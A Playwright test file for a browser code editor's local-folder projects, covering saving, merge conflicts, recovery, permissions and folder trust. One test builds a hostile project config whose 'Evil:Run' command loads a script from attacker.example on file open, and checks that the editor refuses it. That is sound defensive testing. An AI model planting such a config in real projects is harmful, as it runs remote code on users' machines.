/** `local:` projects: a folder on this device (here an OPFS directory) */
import type { Page } from "@playwright/test";
import { test, expect, openPicker, pickerEntry, waitForProject, gotoFile, activeSession, runCommand, waitForSave } from "./fixtures";
import { openFolder, stubPicker, write, read, fileList } from "./local_folder";

const value = (page: Page) => activeSession(page).then((s) => s.value);
const dialog = (page: Page) => page.locator("#dialog");
/**
 * Answers a dialog and lets the editor take the keyboard back. ACE focuses
 * once more from a timer, which would close a goto or command box opened in the
 * same instant (see "the keyboard stays usable" in security.spec.ts).
 */
async function answer(page: Page, button: "OK" | "Cancel") {
    await dialog(page).getByRole("button", { name: button }).click();
    await page.waitForTimeout(200);
}

test("a folder is opened, edited, saved, and reopened from the recent projects", async ({ page }) => {
    await openFolder(page, {
        "/readme.txt": "hello",
        "/src/a.js": "var a;",
        "/node_modules/x/index.js": "no",
        "/.git/HEAD": "no"
    });
    await expect.poll(() => fileList(page)).toEqual(["/readme.txt", "/src/a.js"]);
    await gotoFile(page, "/src/a.js");
    await expect.poll(() => value(page)).toBe("var a;");
    await page.keyboard.press("Control+End");
    await page.keyboard.type(" var b;");
    await waitForSave(page);
    expect(await read(page, "/src/a.js")).toBe("var a; var b;");
    // The editor's own state is not put into the folder
    await page.waitForTimeout(3000);
    expect(await read(page, "/.zedstate")).toBeNull();

    await page.reload();
    await waitForProject(page);
    await expect.poll(() => activeSession(page).then((s) => s.filename)).toBe("/src/a.js");

    await openPicker2(page);
    await pickerEntry(page, "project").click();
    await waitForProject(page);
    await expect.poll(() => value(page)).toBe("var a; var b;");
});

/** The picker again. The first-run screen returns if it was left too fast */
async function openPicker2(page: Page) {
    await page.goto("/editor.html");
    await expect(page.locator("#item-list")).toBeVisible();
    await page.waitForTimeout(1500);
    if (await page.locator("#done").isVisible()) {
        await page.locator("#done").click();
    }
}

const noAutoSave = (page: Page) =>
    page.evaluate(() => (window.zed!.getService("config").getPreferences().saveTimeout = 0));
const notices = (page: Page) => page.locator("#data-notices");
const gate = (page: Page) => page.locator("#local-gate");

/** Starts a save of the active document without waiting for it */
const save = (page: Page) =>
    page.evaluate(() => {
        const zed = window.zed!;
        zed.getService("session_manager").saveSession(zed.getService("editor").getActiveSession());
    });

/** Stops the watcher, so that only the save itself can see a change */
const noPolling = (page: Page) =>
    page.evaluate(() => {
        window.zed!.getService("fs").poll = () => Promise.resolve();
    });

async function openAt(page: Page, path: string, content: string) {
    await gotoFile(page, path);
    await expect.poll(() => value(page)).toBe(content);
}

/** Puts the cursor at the end of `line` (0 based) and types */
async function typeOnLine(page: Page, line: number, text: string) {
    await page.evaluate((line) => window.zed!.getService("editor").getActiveEditor().gotoLine(line + 1, 1000), line);
    await page.keyboard.type(text);
}

test("files can be created, renamed, copied and deleted", async ({ page }) => {
    await openFolder(page, { "/a.txt": "alpha" });
    await gotoFile(page, "/new/deep/file.txt");
    await page.keyboard.type("made");
    await waitForSave(page);
    expect(await read(page, "/new/deep/file.txt")).toBe("made");
    await expect.poll(() => fileList(page)).toContain("/new/deep/file.txt");

    await runCommand(page, "File:Rename");
    await page.locator("#dialog input").fill("/renamed.txt");
    await answer(page, "OK");
    await expect.poll(() => activeSession(page).then((s) => s.filename)).toBe("/renamed.txt");
    expect(await read(page, "/renamed.txt")).toBe("made");
    expect(await read(page, "/new/deep/file.txt")).toBeNull();

    await runCommand(page, "File:Delete");
    await answer(page, "OK");
    await expect.poll(() => read(page, "/renamed.txt")).toBeNull();
    await expect.poll(() => fileList(page)).toEqual(["/a.txt"]);
    expect(await read(page, "/a.txt")).toBe("alpha");
});

test("a change on disk is loaded into a saved file, and files added elsewhere are listed", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    await openAt(page, "/a.txt", "one");
    await write(page, "/a.txt", "changed elsewhere");
    await expect.poll(() => value(page), { timeout: 10_000 }).toBe("changed elsewhere");

    // New files are found when the user comes back after a while
    await write(page, "/b.txt", "new");
    await page.waitForTimeout(10_500);
    await page.evaluate(() => window.dispatchEvent(new Event("focus")));
    await expect.poll(() => fileList(page)).toEqual(["/a.txt", "/b.txt"]);
});

test("a hidden page does not look at the disk", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    await openAt(page, "/a.txt", "one");
    const hide = (hidden: boolean) =>
        page.evaluate((hidden) => {
            Object.defineProperty(document, "hidden", { configurable: true, get: () => hidden });
            document.dispatchEvent(new Event("visibilitychange"));
        }, hidden);
    await hide(true);
    await write(page, "/a.txt", "two");
    await page.waitForTimeout(4500);
    expect(await value(page)).toBe("one");
    await hide(false);
    await expect.poll(() => value(page), { timeout: 1500 }).toBe("two");
});

test("a file deleted elsewhere is closed, or kept if it has unsaved changes", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    await openAt(page, "/a.txt", "one");
    await noAutoSave(page);
    await page.keyboard.type("mine ");
    await page.evaluate(async () => {
        const root = await navigator.storage.getDirectory();
        await (await root.getDirectoryHandle("project")).removeEntry("a.txt");
    });
    await expect(notices(page)).toContainText("was deleted on disk", { timeout: 10_000 });
    expect(await value(page)).toBe("mine one");
    await runCommand(page, "File:Save");
    await expect.poll(() => read(page, "/a.txt")).toBe("mine one");
});

test("a change to the same line as unsaved edits asks, and keeping yours keeps a copy", async ({ page }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noAutoSave(page);
    await typeOnLine(page, 0, " mine");
    await write(page, "/a.txt", "theirs");
    await expect(dialog(page)).toContainText("changed on disk", { timeout: 10_000 });
    expect(await value(page)).toBe("base mine");
    await save(page);
    await page.waitForTimeout(500);
    expect(await read(page, "/a.txt")).toBe("theirs");
    await answer(page, "Cancel");
    await expect.poll(() => read(page, "/a.txt")).toBe("base mine");
    expect(await read(page, "/a.txt.bak")).toBe("theirs");
});

test("a save does not overwrite a change nobody has noticed yet", async ({ page }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noPolling(page);
    await write(page, "/a.txt", "theirs");
    await typeOnLine(page, 0, " mine");
    await expect(dialog(page)).toContainText("changed on disk", { timeout: 10_000 });
    expect(await read(page, "/a.txt")).toBe("theirs");
    await answer(page, "OK");
    await expect.poll(() => value(page)).toBe("theirs");
});

test("a change arriving while the file is being written is not overwritten", async ({ page }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noPolling(page);
    // Another program writes after the editor's content is in the temporary
    // file and before it replaces the real one
    await page.evaluate(() => {
        const proto = FileSystemWritableFileStream.prototype;
        const original = proto.write;
        proto.write = async function (this: FileSystemWritableFileStream, data: any) {
            await original.call(this, data);
            proto.write = original;
            const root = await navigator.storage.getDirectory();
            const handle = await (await root.getDirectoryHandle("project")).getFileHandle("a.txt");
            const other = await handle.createWritable();
            await original.call(other, "theirs");
            await other.close();
        };
    });
    await typeOnLine(page, 0, " mine");
    await expect(dialog(page)).toContainText("changed on disk", { timeout: 10_000 });
    expect(await read(page, "/a.txt")).toBe("theirs");
    expect(await value(page)).toBe("base mine");
    await answer(page, "Cancel");
    await expect.poll(() => read(page, "/a.txt")).toBe("base mine");
});

test("changes to different lines are merged", async ({ page }) => {
    const base = "one\ntwo\nthree\nfour\n";
    await openFolder(page, { "/a.txt": base });
    await openAt(page, "/a.txt", base);
    await noAutoSave(page);
    await typeOnLine(page, 3, " mine");
    await write(page, "/a.txt", "zero\none\ntwo\nthree\nfour\n");
    await expect.poll(() => value(page), { timeout: 10_000 }).toBe("zero\none\ntwo\nthree\nfour mine\n");
    await expect(notices(page)).toContainText("were combined");
    await expect(dialog(page)).toHaveCount(0);
    await save(page);
    await expect.poll(() => read(page, "/a.txt")).toBe("zero\none\ntwo\nthree\nfour mine\n");
});

test("a merge can also happen at the moment of saving, and keeps CRLF and the BOM", async ({ page }) => {
    await openFolder(page, { "/a.txt": "\ufeffone\r\ntwo\r\nthree\r\n" });
    await gotoFile(page, "/a.txt");
    await expect.poll(() => value(page)).toBe("one\r\ntwo\r\nthree\r\n");
    await noPolling(page);
    await write(page, "/a.txt", "\ufeffone\r\ntwo\r\nthree\r\nfour\r\n");
    await typeOnLine(page, 0, "!");
    await expect.poll(() => read(page, "/a.txt"), { timeout: 10_000 }).toBe("\ufeffone!\r\ntwo\r\nthree\r\nfour\r\n");
});

test("files that cannot be read or are not text are not opened or changed", async ({ page, problems }) => {
    await openFolder(page, { "/ok.txt": "fine", "/locked.txt": "precious" });
    await write(page, "/image.bin", [0xff, 0xfe, 0, 0x81]);
    await page.evaluate(() => {
        const proto = FileSystemFileHandle.prototype;
        const original = proto.getFile;
        proto.getFile = function (this: FileSystemFileHandle) {
            return this.name === "locked.txt"
                ? Promise.reject(new DOMException("in use", "NotReadableError"))
                : original.call(this);
        };
    });
    for (const path of ["/locked.txt", "/image.bin"]) {
        await page.keyboard.press("Control+e");
        await page.locator("#gotoinput").pressSequentially(path);
        await expect(page.locator("#gotohint")).toContainText("Return");
        await page.keyboard.press("Enter");
        await expect(dialog(page)).toContainText("Could not open " + path);
        await answer(page, "OK");
        expect((await activeSession(page)).filename).not.toBe(path);
    }
    await page.reload();
    await waitForProject(page);
    expect(await read(page, "/locked.txt")).toBe("precious");
    expect(
        await page.evaluate(async () => {
            const root = await navigator.storage.getDirectory();
            const file = await (await (await root.getDirectoryHandle("project")).getFileHandle("image.bin")).getFile();
            return [...new Uint8Array(await file.arrayBuffer())];
        })
    ).toEqual([0xff, 0xfe, 0, 0x81]);
    problems.errors.length = 0;
});

test("access that has not been granted is asked for with a click", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    await page.evaluate(() => (localStorage.testPermission = "prompt"));
    await page.reload();
    await expect(gate(page)).toContainText("Click to allow access to project");
    // Nothing is asked for without a click
    await page.waitForTimeout(1000);
    expect(await page.evaluate(() => localStorage.testRequests ?? "")).toBe("");

    await gate(page).getByRole("button", { name: "Allow access to project" }).click();
    await expect(gate(page)).toContainText("was not allowed");
    await page.evaluate(() => (localStorage.testGrant = "granted"));
    await gate(page).getByRole("button", { name: "Allow access to project" }).click();
    await waitForProject(page);
    await openAt(page, "/a.txt", "one");
    expect(await page.evaluate(() => localStorage.testRequests)).toBe("gesture;gesture;");
});

test("a folder that is gone is explained, and can be forgotten", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    const address = page.url();
    const remove = () =>
        page.evaluate(async () => {
            await (await navigator.storage.getDirectory()).removeEntry("project", { recursive: true });
        });
    await remove();
    await page.reload();
    await expect(gate(page)).toContainText("moved, renamed or deleted");
    await gate(page).getByRole("button", { name: "Forget this folder" }).click();
    await expect(page.locator("#item-list")).toBeVisible();
    await expect(pickerEntry(page, "project")).toHaveCount(0);
    await page.goto(address);
    await expect(gate(page)).toContainText("not remembered");
});

test("a folder that goes away while open does not lose the text", async ({ page, problems }) => {
    await openFolder(page, { "/a.txt": "one" });
    await openAt(page, "/a.txt", "one");
    await noAutoSave(page);
    await page.keyboard.type("mine ");
    await page.evaluate(async () => {
        await (await navigator.storage.getDirectory()).removeEntry("project", { recursive: true });
    });
    await save(page);
    await expect(notices(page)).toContainText("Could not save /a.txt");
    await expect(notices(page)).toContainText("can no longer be found");
    await page.waitForTimeout(5000);
    expect(await value(page)).toBe("mine one");
    expect((await activeSession(page)).filename).toBe("/a.txt");
    problems.errors.length = 0;
});

test("Project:Forget Folder leaves the files and forgets the rest", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    await runCommand(page, "Project:Forget Folder");
    await answer(page, "OK");
    await expect(page.locator("#item-list")).toBeVisible();
    await expect(pickerEntry(page, "project")).toHaveCount(0);
    expect(await read(page, "/a.txt")).toBe("one");
    expect(
        await page.evaluate(
            () =>
                new Promise((resolve) => {
                    const request = indexedDB.open("zed-local-folders");
                    request.onsuccess = () => {
                        const count = request.result.transaction("folders").objectStore("folders").count();
                        count.onsuccess = () => resolve(count.result);
                    };
                })
        )
    ).toBe(0);
});

test("opening the same folder again reuses its project", async ({ page }) => {
    await openFolder(page);
    const address = page.url();
    await openPicker2(page);
    await pickerEntry(page, "Local Folder").click();
    await waitForProject(page);
    expect(page.url()).toBe(address);
});

test("a local folder is untrusted: its configuration cannot run code", async ({ page }) => {
    const config = {
        preferences: { tabSize: 7, allowRemoteScripts: true },
        commands: { "Evil:Run": { scriptUrl: "https://attacker.example/x.js", inputs: {} } },
        handlers: { open: ["Evil:Run"] }
    };
    await openFolder(page, { "/zedconfig.json": JSON.stringify(config), "/a.txt": "one" });
    await openAt(page, "/a.txt", "one");
    await expect.poll(() => page.evaluate(() => window.zed!.getService("config").getPreference("tabSize"))).toBe(7);
    const report = await page.evaluate(() => {
        const config = window.zed!.getService("config");
        return {
            trusted: config.getProjectReport().trusted,
            command: config.getCommands()["Evil:Run"] ?? null,
            remote: config.getPreference("allowRemoteScripts") ?? null,
            handlers: JSON.stringify(config.getHandlers()).includes("Evil")
        };
    });
    expect(report).toEqual({ trusted: false, command: null, remote: null, handlers: false });
    await expect(page.locator("body")).toContainText("trust", { ignoreCase: true });
});

test("the folder handle is kept apart from anything extension code is given", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    const databases = await page.evaluate(async () => (await indexedDB.databases()).map((db) => db.name!));
    expect(databases).toContain("zed-local-folders");
    // The configuration filesystem, which zed/configfs exposes, is elsewhere
    const config = await page.evaluate(() => window.zed!.getService("configfs").listFiles() as Promise<string[]>);
    expect(config.join()).not.toContain("local");
});

/** Ends the page as a reload does, running the close handlers */
async function reload(page: Page) {
    page.once("dialog", (d) => d.accept());
    await page.reload();
    await waitForProject(page);
}

const recovery = (page: Page) => page.locator("#recovery-dialog");

test("closing the page over a change on disk keeps both versions", async ({ page }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noAutoSave(page);
    await noPolling(page);
    await typeOnLine(page, 0, " mine");
    await write(page, "/a.txt", "theirs");
    await reload(page);
    expect(await read(page, "/a.txt")).toBe("theirs");
    await expect(recovery(page)).toContainText("Unsaved changes to /a.txt");
    // Typing does not answer it
    await page.keyboard.press("Enter");
    await expect(recovery(page)).toBeVisible();

    // Put off: offered again next time
    await recovery(page).getByRole("button", { name: "Not now" }).click();
    await page.reload();
    await waitForProject(page);
    await recovery(page).getByRole("button", { name: "Restore" }).click();
    await expect(dialog(page)).toContainText("changed on disk");
    expect(await value(page)).toBe("base mine");
    expect(await read(page, "/a.txt")).toBe("theirs");
    await answer(page, "Cancel");
    await expect.poll(() => read(page, "/a.txt")).toBe("base mine");
    expect(await read(page, "/a.txt.bak")).toBe("theirs");
    await page.reload();
    await waitForProject(page);
    await page.waitForTimeout(1000);
    await expect(recovery(page)).toHaveCount(0);
});

test("the save at page close goes by what the document was read from", async ({ page }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noAutoSave(page);
    await noPolling(page);
    await typeOnLine(page, 0, " mine");
    await write(page, "/a.txt", "theirs");
    // Something else reads the file, as a project search does: the backend has
    // now seen the other version, the document has not
    await page.evaluate(() => window.zed!.getService("fs").readFile("/a.txt"));
    await reload(page);
    expect(await read(page, "/a.txt")).toBe("theirs");
});

test("text that could not be written when the page closed is offered again", async ({ page, problems }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noAutoSave(page);
    await page.keyboard.type("unsaved ");
    await page.evaluate(() => {
        FileSystemFileHandle.prototype.createWritable = () => new Promise(() => {});
    });
    await reload(page);
    expect(await read(page, "/a.txt")).toBe("base");
    await recovery(page).getByRole("button", { name: "Restore" }).click();
    await expect.poll(() => read(page, "/a.txt")).toBe("unsaved base");
    await page.reload();
    await waitForProject(page);
    await page.waitForTimeout(1000);
    await expect(recovery(page)).toHaveCount(0);
    problems.errors.length = 0;
});

test("no copy is offered when the save at page close succeeded or was discarded", async ({ page }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noAutoSave(page);
    await page.keyboard.type("x ");
    page.once("dialog", (d) => d.dismiss());
    await page.evaluate(() => location.reload());
    // The user stayed: the save goes on
    await expect.poll(() => read(page, "/a.txt")).toBe("x base");
    await page.reload();
    await waitForProject(page);
    await page.waitForTimeout(1000);
    await expect(recovery(page)).toHaveCount(0);
});

test("a copy whose text is already in the file is removed without asking", async ({ page }) => {
    await openFolder(page, { "/a.txt": "base" });
    await openAt(page, "/a.txt", "base");
    await noAutoSave(page);
    await page.keyboard.type("x ");
    // The write finishes, but the page goes before the copy is removed
    await page.evaluate(() => {
        window.zed!.getService("fs").recovery.drop = () => {};
    });
    page.once("dialog", (d) => d.dismiss());
    await page.evaluate(() => location.reload());
    await expect.poll(() => read(page, "/a.txt")).toBe("x base");
    const copies = () =>
        page.evaluate(() => Object.keys(localStorage).filter((key) => key.startsWith("zedRecovery:")).length);
    expect(await copies()).toBe(1);
    await page.reload();
    await waitForProject(page);
    await expect.poll(copies).toBe(0);
    await expect(recovery(page)).toHaveCount(0);
});

test("without the folder picker the project picker says why", async ({ page }) => {
    await page.addInitScript(() => {
        delete (window as any).showDirectoryPicker;
    });
    await openPicker(page);
    await expect(page.locator("#item-list")).toContainText("Local folders need Chrome or Edge");
    await expect(pickerEntry(page, "Local Folder")).toHaveCount(0);
    await page.goto("/editor.html?url=local%3Aabc&title=x");
    await expect(gate(page)).toContainText("cannot open folders");
});

test("cancelling the folder picker leaves the project picker working", async ({ page }) => {
    await page.addInitScript(() => {
        window.showDirectoryPicker = () => Promise.reject(new DOMException("no", "AbortError"));
    });
    await openPicker(page);
    await pickerEntry(page, "Local Folder").click();
    await expect(page.locator("#item-list")).toBeVisible();
    await pickerEntry(page, "Scratch").click();
    await waitForProject(page);
});

test("dropping a folder on the project picker opens it", async ({ page }) => {
    await stubPicker(page);
    await openPicker(page);
    await write(page, "/dropped.txt", "here", "dropped");
    await page.evaluate(async () => {
        const handle = await (await navigator.storage.getDirectory()).getDirectoryHandle("dropped");
        DataTransferItem.prototype.getAsFileSystemHandle = () => Promise.resolve(handle);
        const data = new DataTransfer();
        data.items.add(new File([""], "dropped"));
        document.body.dispatchEvent(new DragEvent("drop", { dataTransfer: data, bubbles: true, cancelable: true }));
    });
    await expect(page).toHaveURL(/url=local%3A/);
    await waitForProject(page);
    await expect.poll(() => fileList(page)).toEqual(["/dropped.txt"]);
});

test("a rename to another spelling of the same file is refused", async ({ page }) => {
    await openFolder(page, { "/a.txt": "alpha" });
    await openAt(page, "/a.txt", "alpha");
    // OPFS tells "a" from "A"; stand in for the disks of Mac and Windows
    await page.evaluate(() => {
        window.zed!.getService("fs").isSameFile = () => Promise.resolve(true);
    });
    await runCommand(page, "File:Rename");
    await page.locator("#dialog input").fill("/A.txt");
    await answer(page, "OK");
    await expect(dialog(page)).toContainText("does not tell /a.txt and /A.txt apart");
    await answer(page, "OK");
    expect(await read(page, "/a.txt")).toBe("alpha");
    expect(await read(page, "/A.txt")).toBeNull();
});

test("access withdrawn while open: the text stays, and one click asks again", async ({ page, problems }) => {
    await openFolder(page, { "/a.txt": "one" });
    await openAt(page, "/a.txt", "one");
    await noAutoSave(page);
    await noPolling(page);
    await page.keyboard.type("mine ");
    await page.evaluate(() => {
        const proto = FileSystemFileHandle.prototype;
        const original = proto.getFile;
        proto.getFile = function (this: FileSystemFileHandle) {
            return localStorage.testGrant
                ? original.call(this)
                : Promise.reject(new DOMException("no", "NotAllowedError"));
        };
    });
    await save(page);
    await expect(notices(page)).toContainText("has been withdrawn");
    await page.evaluate(() => (localStorage.testGrant = "granted"));
    await notices(page).getByRole("button", { name: "Allow access" }).click();
    expect(await page.evaluate(() => localStorage.testRequests)).toBe("gesture;");
    await expect(page.locator(".ace_text-input:focus")).toHaveCount(1);
    // ACE focuses once more from a timer, which would close the command box
    // (see "the keyboard stays usable" in security.spec.ts)
    await page.waitForTimeout(200);
    await runCommand(page, "File:Save");
    await expect.poll(() => read(page, "/a.txt")).toBe("mine one");
    problems.errors.length = 0;
});

test("removing a folder from the recent projects forgets its handle", async ({ page }) => {
    await openFolder(page, { "/a.txt": "one" });
    const address = page.url();
    await expect.poll(() => page.evaluate(() => localStorage.recentProjects ?? "")).toContain("local:");
    await openPicker2(page);
    await expect(pickerEntry(page, "project")).toHaveCount(1);
    await page.keyboard.press("Control+Delete");
    await expect(pickerEntry(page, "project")).toHaveCount(0);
    await page.goto(address);
    await expect(gate(page)).toContainText("not remembered");
});
